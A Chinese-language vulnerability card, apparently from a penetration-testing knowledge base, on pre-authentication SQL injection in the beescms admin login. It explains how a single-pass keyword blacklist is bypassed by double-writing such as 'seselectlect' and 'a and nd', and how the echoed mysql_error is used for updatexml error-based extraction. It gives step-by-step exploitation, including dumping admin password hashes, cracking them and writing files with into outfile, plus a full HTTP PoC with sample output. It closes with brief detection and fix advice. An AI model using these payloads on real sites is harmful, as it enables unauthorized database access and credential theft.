---
id: web-generic-sqli-beescms-login-blacklist-double-write-error-injection
title: beescms 登录处 SQL 注入：fl_value 单次黑名单可双写绕过，query() 报错回显 updatexml 读库
type: scenario
domain: web
path: web/generic/sqli
technique: php-single-pass-keyword-blacklist-double-write-login-error-sqli
aliases:
- beescms 登录注入
- fl_value 绕过
- 双写绕过 select and
- admin/login.php SQL注入
- updatexml 登录报错注入
- htmlspecialchars 单引号
tags:
- sqli
- php
- mysql
- blacklist-bypass
- double-write
- updatexml
- error-based
- login
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:53:47+08:00'
  notes: 已对照原文与图9-16核对：ck_login 分支、fl_value 正则（实际带 /i，原稿误称区分大小写，已修正为仅双写绕过）、htmlspecialchars 默认 ENT_COMPAT、query() 回显 mysql_error 与 updatexml 双写 payload 均一致；未复跑环境，WAF/验证码未验证。
---

## 一句话结论

beescms 后台登录 `admin/login.php?action=ck_login` 把 `user` 经 `fl_value()` 单次 `preg_replace` 黑名单与 `htmlspecialchars()`（默认只编码双引号）处理后直接拼进 `admin_name='...'` 查询；由于黑名单只替换一遍、单引号未被编码，可用双写（`a and nd` 还原为 `and`、`seselectlect` 还原为 `select`）恢复语法，再借 `query()` 把 `mysql_error()` 原样回显的特性做 `updatexml` 报错注入，未登录即可读库。

## 原理

- 登录逻辑位于 `admin/login.php` 的 `ck_login` 分支：`$user=fl_html(fl_value($_POST['user']))`，随后 `check_login($user,$password)` 执行 `select id,admin_name,admin_password,admin_purview,is_disable from bees_admin where admin_name='".$user."' limit 0,1`，双引号只是 PHP 拼接语法，进入 SQL 的就是一个单引号字符串上下文。
- `fl_value()` 用一条 `preg_replace` 把 `select|insert | update | and | in | on | left | joins | delete | ... | union | from | where | group | into | load_file | outfile` 等关键字替换为空。这是**单次、非递归**的替换：被删掉关键字后拼回来的字符不会再被扫描，因此 `seselectlect` 删除一次 `select` 后恰好剩下 `select`；带空格的 ` and ` 同理，`a and nd` 删除中间的 ` and ` 后剩下 `and`。
- 该正则带 `/i` 修饰符、大小写不敏感：`AND`、`SELECT`、`Union` 等大写变体同样会被删除，不能作为绕过路径；原文所说的大小写绕过在本代码上不成立，真正可用的是单次替换造成的双写重叠。
- `fl_html()` 是 `htmlspecialchars($str)`，默认 flags 为 `ENT_COMPAT`：只编码双引号，**不编码单引号**。所以 `'` 原样进入 SQL，可以闭合 `admin_name='` 的字符串。
- `check_login()` 调 `fetch_asc()` → `query()`；`query()` 在 `mysql_query` 失败时执行 `err('操作数据库失败'.mysql_error()."<br>sql:{$sql}", ...)`，把 MySQL 报错原文和完整 SQL 语句渲染到页面上。错误回显就是现成的注入出口。
- `updatexml(XML_document, XPath_string, new_value)` 的第二个参数必须是合法 XPath；传入 `concat(0x7e,(select ...),0x7e)` 会得到 `~结果~` 形式的非法路径，MySQL 在 `XPATH syntax error` 报错里回显这段字符串，用 `~` 作边界即可稳定截取查询结果。
- `#` 注释掉拼接在末尾的 `' limit 0,1`，payload 无需关心后续引号配对。

## 触发条件

- 目标为 beescms 企业网站管理系统，`/admin/login.php` 可访问且登录表单提交到 `action=ck_login`。
- 登录未开启验证码，或 `$_sys['safe_open']` 中不含验证码开关（含验证码时需先取正确 code）。
- 服务器按代码默认方式回显数据库错误（此 CMS 在 `query()` 中主动拼接 `mysql_error()` 与 SQL 原文）。
- 无 WAF 拦截 `updatexml`/`extractvalue` 或关键字双写特征。

## 利用步骤

1. 在登录框用户名输入 `admin'` 提交，页面出现 `You have an error in your SQL syntax` 并附带完整 SQL，确认单引号逃逸与报错回显。
2. 构造双写 + 报错 payload 读取库名：
   `admin'a and nd updatexml(1,concat(0x7e,(seselectlect database()),0x7e),1)#`
   密码可随意填，`submit` 字段存在即可进入登录分支。
3. 按同样方式替换 `database()` 为 `user()`、`version()`，或从 `information_schema.tables/columns` 逐条取表名、列名。
4. 读 `bees_admin` 的 `admin_name` 与 `admin_password`（MD5）并爆破弱口令，或结合登录查询返回行做后续利用；也可尝试 `into outfile` 写文件（需 FILE 权限与目录可写）。
5. 若某个双写位置被额外规则命中，可换同等重叠写法（如 `selselectect`）；大写关键字在本 CMS 无效（正则带 `/i`），需要调整时只改双写位置与注释符（`#`、`-- `）。

## PoC

```http
POST /admin/login.php?action=ck_login HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

submit=1&user=admin'a and nd updatexml(1,concat(0x7e,(seselectlect database()),0x7e),1)%23&password=x
```

```text
# 页面回显（节选）
操作数据库失败XPATH syntax error: '~beescms~'
sql:select id,admin_name,admin_password,admin_purview,is_disable from bees_admin where admin_name='admin'and updatexml(1,concat(0x7e,(select database()),0x7e),1)# limit 0,1
```

## 变体与关联

- 变体：若黑名单退化为大小写敏感的 `str_replace`，大写关键字也可用；本 CMS 的 `preg_replace` 带 `/i`，大小写变体同样被删，只能靠双写。若规则改为循环替换，双写失效。
- 变体：黑名单中带空格的关键字（` and `、` union `、` from `）双写时要保留空格位置，`a and nd` 删除中间的 ` and ` 后还原为 `and`。
- 变体：报错出口还可换 `extractvalue(1,concat(0x7e,(...)))`；若 `updatexml` 被拦，尝试 `floor(rand()*2)` 报错或时间盲注。
- 关联：[[web-generic-sqli-login-union-forge-admin-known-md5]] 是同一登录点上的 UNION 伪造管理员行路径；[[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]] 是大小写敏感黑名单 + 反斜杠吞引号的盲注形态；本卡是「单次替换双写 + 单引号未编码 + 报错回显」的组合。
- 边界：登录输入经过 `addslashes`/`mysqli_real_escape_string` 转义单引号、使用参数化查询、关闭数据库错误回显或统一错误页时，链断。

## 检测与防御

- 检测：登录请求的 `user` 出现单引号、`updatexml`/`extractvalue`、`seselectlect`/`a and nd` 等重叠关键字或全大写 SQL 关键字；响应中出现 `XPATH syntax error` 或带 SQL 原文的错误页。
- 修复：登录查询改为参数化（预处理绑定 `admin_name`）；不要依赖关键字黑名单，尤其不能做单次替换；关闭 `mysql_error()` 回显，统一错误提示。
- 加固：`htmlspecialchars` 显式使用 `ENT_QUOTES` 并非 SQL 防护手段，只能作为输出编码；后台登录增加验证码、失败限速与告警。
